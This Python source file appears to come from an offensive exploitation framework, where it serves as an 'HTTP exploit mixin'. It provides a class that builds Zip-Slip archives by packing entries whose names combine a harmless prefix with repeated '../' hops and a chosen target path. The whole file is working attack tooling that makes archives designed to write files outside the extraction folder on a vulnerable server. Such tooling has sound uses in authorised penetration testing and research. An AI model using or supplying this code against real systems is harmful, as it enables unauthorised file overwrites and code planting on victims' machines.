#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Generic Zip-Slip archive builders (HTTP exploit mixin)."""

from __future__ import annotations

import io
import zipfile
from typing import Mapping, Union

from core.framework.base_module import BaseModule

ZipEntryMap = Mapping[str, Union[bytes, str]]


class ZipSlipArchive(BaseModule):
    """Build ZIP archives whose entries use relative path traversal names."""

    @classmethod
    def zip_from_entries(
        cls,
        entries: ZipEntryMap,
        *,
        compression: int = zipfile.ZIP_DEFLATED,
    ) -> bytes:
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", compression) as zf:
            for name, content in entries.items():
                data = content if isinstance(content, bytes) else content.encode()
                zf.writestr(name, data)
        return buf.getvalue()

    @classmethod
    def traversal_entry(cls, prefix: str, dotdot_count: int, target: str) -> str:
        """Join a benign prefix with ``../`` hops and a destination path."""
        hops = "/".join([".."] * max(int(dotdot_count), 1))
        prefix = prefix.strip("/\\")
        target = target.lstrip("/\\")
        if prefix:
            return f"{prefix}/{hops}/{target}".replace("//", "/")
        return f"{hops}/{target}"